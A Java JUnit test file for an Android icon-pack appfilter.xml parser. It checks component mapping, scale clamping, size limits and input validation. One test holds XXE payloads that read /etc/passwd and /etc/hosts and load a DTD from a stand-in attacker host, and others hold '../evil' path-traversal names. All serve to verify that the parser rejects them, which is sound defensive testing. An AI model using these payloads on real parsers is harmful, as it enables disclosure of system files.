package com.monoui.app.core;

import static org.junit.Assert.assertEquals;
import static org.junit.Assert.assertFalse;
import static org.junit.Assert.assertNotNull;
import static org.junit.Assert.assertNull;
import static org.junit.Assert.assertTrue;
import static org.junit.Assert.fail;

import java.io.ByteArrayInputStream;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

import org.junit.Test;

public class AppFilterParserTest {

    private static InputStream stream(String xml) {
        return new ByteArrayInputStream(xml.getBytes(StandardCharsets.UTF_8));
    }

    private static AppFilterParser.AppFilterData parse(String xml) {
        return AppFilterParser.parseXmlStream(stream(xml));
    }

    private static void assertParseRejected(String xml) {
        try {
            parse(xml);
            fail("Expected IllegalArgumentException for payload: "
                + xml.substring(0, Math.min(80, xml.length())));
        } catch (IllegalArgumentException expected) {
            // expected
        }
    }

    @Test
    public void parsesItemsScaleAndFallbackRulesFromValidXml() {
        String xml = "<appfilter>"
            + "<item component=\"ComponentInfo{com.foo/com.foo.Main}\" drawable=\"Foo_Icon\"/>"
            + "<item component=\"ComponentInfo{com.foo/.Alias}\" drawable=\"foo_alias\"/>"
            + "<item component=\"ComponentInfo{com.bar/com.bar.Main}\" drawable=\"bar_icon\"/>"
            + "<scale factor=\"0.85\"/>"
            + "<iconback img1=\"back1\" img2=\"back2\" img=\"back0\"/>"
            + "<iconmask mask=\"mymask\"/>"
            + "<iconupon upon=\"myupon\"/>"
            + "<calendar component=\"ComponentInfo{com.cal/.CalMain}\" prefix=\"cal_\"/>"
            + "</appfilter>";
        AppFilterParser.AppFilterData data = parse(xml);

        assertEquals(3, data.componentToDrawable.size());
        assertEquals("foo_icon", data.componentToDrawable.get("com.foo/com.foo.Main"));
        assertEquals("foo_alias", data.componentToDrawable.get("com.foo/com.foo.Alias"));
        assertEquals("bar_icon", data.componentToDrawable.get("com.bar/com.bar.Main"));

        assertEquals("foo_icon", data.packageFallbackDrawable.get("com.foo"));
        assertEquals("bar_icon", data.packageFallbackDrawable.get("com.bar"));

        assertEquals("cal_", data.calendarPrefixes.get("com.cal/com.cal.CalMain"));
        assertEquals(0.85f, data.scaleFactor, 0.0001f);
        assertEquals(Arrays.asList("back0", "back1", "back2"), data.iconBacks);
        assertEquals("mymask", data.iconMask);
        assertEquals("myupon", data.iconUpon);
    }

    @Test
    public void resolveDrawablePrioritizesCalendarThenExactThenPackageFallback() {
        String xml = "<appfilter>"
            + "<item component=\"ComponentInfo{com.foo/com.foo.Main}\" drawable=\"foo_icon\"/>"
            + "<item component=\"ComponentInfo{com.foo/com.foo.Alias}\" drawable=\"foo_alias\"/>"
            + "<item component=\"ComponentInfo{com.cal/com.cal.Main}\" drawable=\"static_cal\"/>"
            + "<calendar component=\"ComponentInfo{com.cal/com.cal.Main}\" prefix=\"cal_\"/>"
            + "</appfilter>";
        AppFilterParser.AppFilterData data = parse(xml);

        // Dynamic calendar wins over the exact static mapping.
        assertEquals("cal_15", data.resolveDrawable("com.cal/com.cal.Main", "com.cal", 15));
        assertEquals("cal_1", data.resolveDrawable("com.cal/com.cal.Main", "com.cal", 0));
        assertEquals("cal_31", data.resolveDrawable("com.cal/com.cal.Main", "com.cal", 99));
        assertEquals("cal_1", data.resolveDrawable("com.cal/com.cal.Main", "com.cal", -5));

        // Exact component hit.
        assertEquals("foo_icon", data.resolveDrawable("com.foo/com.foo.Main", null, 0));

        // Package fallback hit for an alias not listed in appfilter.xml.
        assertEquals("foo_icon", data.resolveDrawable("com.foo/com.foo.Unknown", null, 5));
        assertEquals("foo_icon", data.resolveDrawable("not-a-component", "com.foo", 5));

        // Misses return null.
        assertNull(data.resolveDrawable("com.unknown/com.unknown.Main", "com.unknown", 5));
        assertNull(data.resolveDrawable(null, null, 5));
        assertNull(data.resolveDrawable("garbage", null, 5));
    }

    @Test
    public void builderAcceptsPullParserEventsIdentically() {
        AppFilterParser.AppFilterBuilder builder = new AppFilterParser.AppFilterBuilder();
        Map<String, String> item = new LinkedHashMap<>();
        item.put("component", "ComponentInfo{com.pkg/.Main}");
        item.put("drawable", "Pkg_Icon");
        builder.onElement("item", item);

        Map<String, String> scale = new LinkedHashMap<>();
        scale.put("factor", "1.1");
        builder.onElement("scale", scale);

        Map<String, String> back = new LinkedHashMap<>();
        back.put("img", "b0");
        back.put("img1", "b1");
        back.put("img2", "b2");
        builder.onElement("iconback", back);

        Map<String, String> mask = new LinkedHashMap<>();
        mask.put("img", "legacy_mask");
        builder.onElement("iconmask", mask);

        Map<String, String> upon = new LinkedHashMap<>();
        upon.put("img", "legacy_upon");
        builder.onElement("iconupon", upon);

        Map<String, String> cal = new LinkedHashMap<>();
        cal.put("component", "com.cal/com.cal.Main");
        cal.put("prefix", "calendar_");
        builder.onElement("calendar", cal);

        AppFilterParser.AppFilterData data = builder.build();
        assertEquals("pkg_icon", data.componentToDrawable.get("com.pkg/com.pkg.Main"));
        assertEquals("pkg_icon", data.packageFallbackDrawable.get("com.pkg"));
        assertEquals(1.1f, data.scaleFactor, 0.0001f);
        assertEquals(Arrays.asList("b0", "b1", "b2"), data.iconBacks);
        assertEquals("legacy_mask", data.iconMask);
        assertEquals("legacy_upon", data.iconUpon);
        assertEquals("calendar_7", data.resolveDrawable("com.cal/com.cal.Main", "com.cal", 7));

        // Later events never leak into an already-built snapshot.
        Map<String, String> another = new LinkedHashMap<>();
        another.put("component", "ComponentInfo{com.other/.Main}");
        another.put("drawable", "other_icon");
        builder.onElement("item", another);
        assertEquals(1, data.componentToDrawable.size());
        assertNull(data.componentToDrawable.get("com.other/com.other.Main"));
        assertEquals(2, builder.build().componentToDrawable.size());

        // Defensive null handling.
        builder.onElement(null, null);
        builder.onElement("item", null);
        builder.onElement("item", new LinkedHashMap<>());
    }

    @Test
    public void scaleFactorIsClampedBetween04And13WithSafeDefault() {
        assertEquals(0.4f, parse("<appfilter><scale factor=\"0.1\"/></appfilter>").scaleFactor, 0f);
        assertEquals(0.4f, parse("<appfilter><scale factor=\"0.4\"/></appfilter>").scaleFactor, 0f);
        assertEquals(1.3f, parse("<appfilter><scale factor=\"5.0\"/></appfilter>").scaleFactor, 0f);
        assertEquals(1.3f, parse("<appfilter><scale factor=\"1.3\"/></appfilter>").scaleFactor, 0f);
        assertEquals(0.85f, parse("<appfilter><scale factor=\"0.85\"/></appfilter>").scaleFactor,
            0.0001f);
        assertEquals(1.0f, parse("<appfilter></appfilter>").scaleFactor, 0f);
        assertEquals(1.0f, parse("<appfilter><scale factor=\"not-a-number\"/></appfilter>")
            .scaleFactor, 0f);
        assertEquals(1.0f, parse("<appfilter><scale factor=\"NaN\"/></appfilter>").scaleFactor, 0f);
        assertEquals(1.0f, parse("<appfilter><scale factor=\"Infinity\"/></appfilter>").scaleFactor, 0f);
    }

    @Test
    public void defaultsAreSafeForEmptyDocument() {
        AppFilterParser.AppFilterData data = parse("<appfilter/>");
        assertTrue(data.componentToDrawable.isEmpty());
        assertTrue(data.packageFallbackDrawable.isEmpty());
        assertTrue(data.calendarPrefixes.isEmpty());
        assertTrue(data.iconBacks.isEmpty());
        assertNull(data.iconMask);
        assertNull(data.iconUpon);
        assertEquals(1.0f, data.scaleFactor, 0f);
        assertNull(data.resolveDrawable("com.a/com.a.Main", "com.a", 15));
    }

    @Test
    public void rejectsDoctypeAndXxeEntityPayloads() {
        assertParseRejected("<?xml version=\"1.0\"?>"
            + "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>"
            + "<appfilter><item component=\"ComponentInfo{com.foo/.Main}\" "
            + "drawable=\"&xxe;\"/></appfilter>");
        assertParseRejected("<!DOCTYPE appfilter SYSTEM \"http://evil.example/evil.dtd\">"
            + "<appfilter/>");
        assertParseRejected("<!doctype appfilter><appfilter/>");
        assertParseRejected("<!ENTITY xxe SYSTEM \"file:///etc/passwd\">"
            + "<appfilter><item component=\"ComponentInfo{com.foo/.Main}\" "
            + "drawable=\"&xxe;\"/></appfilter>");
        assertParseRejected("<!entity xxe SYSTEM \"file:///etc/hosts\"><appfilter/>");
    }

    @Test
    public void rejectsStreamsLargerThanTwoMegabytesAndAcceptsExactLimit() {
        int limit = 2 * 1024 * 1024;
        String prefix = "<appfilter><item component=\"p/c\" drawable=\"d_\"/><!--";
        String suffix = "--></appfilter>";
        int padding = limit - prefix.length() - suffix.length();
        StringBuilder exact = new StringBuilder(limit);
        exact.append(prefix);
        for (int i = 0; i < padding; i++) {
            exact.append('a');
        }
        exact.append(suffix);
        assertEquals(limit, exact.length());
        AppFilterParser.AppFilterData atLimit = parse(exact.toString());
        assertEquals("d_", atLimit.componentToDrawable.get("p/c"));

        StringBuilder over = new StringBuilder(limit + 1);
        over.append(prefix);
        for (int i = 0; i < padding + 1; i++) {
            over.append('a');
        }
        over.append(suffix);
        assertEquals(limit + 1, over.length());
        assertParseRejected(over.toString());
    }

    @Test
    public void capsItemEntriesAt30000GracefullyThroughStreamAndBuilder() {
        StringBuilder xml = new StringBuilder("<appfilter>");
        int total = 30050;
        for (int i = 0; i < total; i++) {
            xml.append("<item component=\"p").append(i)
                .append("/c\" drawable=\"d").append(i).append("\"/>");
        }
        xml.append("</appfilter>");
        assertTrue("fixture must fit under 2MB stream cap",
            xml.length() < 2 * 1024 * 1024);
        AppFilterParser.AppFilterData data = parse(xml.toString());
        assertEquals(30000, data.componentToDrawable.size());
        assertEquals("d0", data.componentToDrawable.get("p0/c"));
        assertEquals("d29999", data.componentToDrawable.get("p29999/c"));
        assertNull(data.componentToDrawable.get("p30000/c"));
        assertFalse(data.packageFallbackDrawable.containsKey("p30000"));

        AppFilterParser.AppFilterBuilder builder = new AppFilterParser.AppFilterBuilder();
        for (int i = 0; i < 30010; i++) {
            Map<String, String> attrs = new LinkedHashMap<>();
            attrs.put("component", "p" + i + "/c");
            attrs.put("drawable", "d" + i);
            builder.onElement("item", attrs);
        }
        assertEquals(30000, builder.build().componentToDrawable.size());
        assertEquals("d29999", builder.build().componentToDrawable.get("p29999/c"));
    }

    @Test
    public void rejectsPathTraversalSpacesAndMalformedDrawableNames() {
        String long128 = "a" + repeat('b', 127);
        String long129 = "a" + repeat('b', 128);
        assertEquals(128, long128.length());
        assertEquals(129, long129.length());
        String xml = "<appfilter>"
            + "<item component=\"p/a\" drawable=\"../evil\"/>"
            + "<item component=\"p/b\" drawable=\"a/b\"/>"
            + "<item component=\"p/c\" drawable=\"a b\"/>"
            + "<item component=\"p/d\" drawable=\"1digit\"/>"
            + "<item component=\"p/e\" drawable=\"foo-bar\"/>"
            + "<item component=\"p/f\" drawable=\"\"/>"
            + "<item component=\"p/g\" drawable=\"" + long129 + "\"/>"
            + "<item component=\"p/h\" drawable=\"" + long128 + "\"/>"
            + "<item component=\"p/i\" drawable=\"Valid_Name2\"/>"
            + "</appfilter>";
        AppFilterParser.AppFilterData data = parse(xml);
        assertEquals(2, data.componentToDrawable.size());
        assertEquals("valid_name2", data.componentToDrawable.get("p/i"));
        assertEquals(long128.toLowerCase(java.util.Locale.ROOT), data.componentToDrawable.get("p/h"));
        for (String badKey : Arrays.asList("p/a", "p/b", "p/c", "p/d", "p/e", "p/f", "p/g")) {
            assertFalse("must reject " + badKey, data.componentToDrawable.containsKey(badKey));
        }
    }

    @Test
    public void malformedItemAndCalendarEntriesAreIgnoredWithoutThrowing() {
        String xml = "<appfilter>"
            + "<item component=\"not-a-component\" drawable=\"ok_bad_component\"/>"
            + "<item component=\"ComponentInfo{com.foo/com.foo.Main\" drawable=\"ok_broken\"/>"
            + "<item component=\"ComponentInfo{com.foo}\" drawable=\"ok_no_slash\"/>"
            + "<item component=\"ComponentInfo{/com.foo.Main}\" drawable=\"ok_no_pkg\"/>"
            + "<item component=\"ComponentInfo{com.foo/}\" drawable=\"ok_no_cls\"/>"
            + "<item component=\"ComponentInfo{com.foo/com.foo Main}\" drawable=\"ok_space\"/>"
            + "<item component=\"ComponentInfo{com.foo/com.foo.Main}\"/>"
            + "<item drawable=\"ok_missing_component\"/>"
            + "<item component=\"\" drawable=\"ok_empty_component\"/>"
            + "<item component=\"ComponentInfo{com.foo/.Main}\" drawable=\"ok_good\"/>"
            + "<calendar component=\"ComponentInfo{com.cal/.Main}\" prefix=\"../bad\"/>"
            + "<calendar component=\"ComponentInfo{com.cal/.Main}\" prefix=\"cal space\"/>"
            + "<calendar component=\"bad\" prefix=\"good_\"/>"
            + "<calendar component=\"ComponentInfo{com.cal/.Main}\"/>"
            + "<iconback img=\"../evil\"/>"
            + "<iconmask mask=\"../evil\"/>"
            + "<iconupon upon=\"a b\"/>"
            + "</appfilter>";
        AppFilterParser.AppFilterData data = parse(xml);
        assertEquals(1, data.componentToDrawable.size());
        assertEquals("ok_good", data.componentToDrawable.get("com.foo/com.foo.Main"));
        assertTrue(data.calendarPrefixes.isEmpty());
        assertTrue(data.iconBacks.isEmpty());
        assertNull(data.iconMask);
        assertNull(data.iconUpon);
    }

    @Test
    public void normalizesComponentShorthandAndRejectsAmbiguousWhitespace() {
        String xml = "<appfilter>"
            + "<item component=\"ComponentInfo{com.short/.Main}\" drawable=\"short_icon\"/>"
            + "<item component=\"ComponentInfo{com.full/com.full.ui.Main}\" drawable=\"full_icon\"/>"
            + "<item component=\"ComponentInfo{com.rel/Main}\" drawable=\"rel_icon\"/>"
            + "<item component=\"ComponentInfo{ com.space /.Main}\" drawable=\"space_icon\"/>"
            + "</appfilter>";
        AppFilterParser.AppFilterData data = parse(xml);
        assertEquals("short_icon", data.componentToDrawable.get("com.short/com.short.Main"));
        assertEquals("full_icon", data.componentToDrawable.get("com.full/com.full.ui.Main"));
        assertEquals("rel_icon", data.componentToDrawable.get("com.rel/Main"));
        assertNull(data.componentToDrawable.get(" com.space /com.space .Main"));
        assertEquals(3, data.componentToDrawable.size());
    }

    @Test
    public void packageFallbackKeepsFirstDrawableSeen() {
        String xml = "<appfilter>"
            + "<item component=\"ComponentInfo{com.pkg/com.pkg.Main}\" drawable=\"first_icon\"/>"
            + "<item component=\"ComponentInfo{com.pkg/com.pkg.Second}\" drawable=\"second_icon\"/>"
            + "</appfilter>";
        AppFilterParser.AppFilterData data = parse(xml);
        assertEquals("first_icon", data.packageFallbackDrawable.get("com.pkg"));
        assertEquals("first_icon", data.componentToDrawable.get("com.pkg/com.pkg.Main"));
        assertEquals("second_icon", data.componentToDrawable.get("com.pkg/com.pkg.Second"));
    }

    @Test
    public void supportsIconBackVariantsAndMultipleScaleTags() {
        String xml = "<appfilter>"
            + "<iconback img1=\"only_one\"/>"
            + "<iconback img=\"with_base\" img2=\"second\"/>"
            + "<scale factor=\"2.0\"/>"
            + "<scale factor=\"0.5\"/>"
            + "<iconmask img=\"mask_via_img\"/>"
            + "<iconupon img=\"upon_via_img\"/>"
            + "</appfilter>";
        AppFilterParser.AppFilterData data = parse(xml);
        assertEquals(Arrays.asList("only_one", "with_base", "second"), data.iconBacks);
        assertEquals(0.5f, data.scaleFactor, 0f);
        assertEquals("mask_via_img", data.iconMask);
        assertEquals("upon_via_img", data.iconUpon);
    }

    @Test
    public void namespacePrefixedElementsAreHandledByLocalName() {
        String xml = "<x:appfilter xmlns:x=\"urn:monoui:appfilter\">"
            + "<x:item component=\"ComponentInfo{com.ns/com.ns.Main}\" drawable=\"ns_icon\"/>"
            + "</x:appfilter>";
        AppFilterParser.AppFilterData data = parse(xml);
        assertEquals("ns_icon", data.componentToDrawable.get("com.ns/com.ns.Main"));
    }

    @Test
    public void rejectsNullAndMalformedXmlDocuments() {
        try {
            AppFilterParser.parseXmlStream(null);
            fail("Expected IllegalArgumentException for null stream");
        } catch (IllegalArgumentException expected) {
            // expected
        }
        assertParseRejected("<appfilter><item component=\"com.a/.Main\" drawable=\"a\">");
        assertParseRejected("this is not xml at all");
        assertParseRejected("<appfilter><item component=\"com.a/.Main\" drawable=\"a\"/></wrong>");
    }

    @Test
    public void dataCollectionsAreDefensivelyUnmodifiable() {
        String xml = "<appfilter>"
            + "<item component=\"ComponentInfo{com.a/com.a.Main}\" drawable=\"a_icon\"/>"
            + "<calendar component=\"ComponentInfo{com.cal/.Main}\" prefix=\"cal_\"/>"
            + "<iconback img=\"back\"/>"
            + "</appfilter>";
        AppFilterParser.AppFilterData data = parse(xml);
        assertNotNull(data.iconBacks);
        try {
            data.componentToDrawable.put("x/y", "z");
            fail("componentToDrawable must be unmodifiable");
        } catch (UnsupportedOperationException expected) {
            // expected
        }
        try {
            data.packageFallbackDrawable.put("x", "z");
            fail("packageFallbackDrawable must be unmodifiable");
        } catch (UnsupportedOperationException expected) {
            // expected
        }
        try {
            data.calendarPrefixes.put("x/y", "p_");
            fail("calendarPrefixes must be unmodifiable");
        } catch (UnsupportedOperationException expected) {
            // expected
        }
        try {
            data.iconBacks.add("evil");
            fail("iconBacks must be unmodifiable");
        } catch (UnsupportedOperationException expected) {
            // expected
        }
    }

    private static String repeat(char ch, int count) {
        char[] chars = new char[count];
        Arrays.fill(chars, ch);
        return new String(chars);
    }
}
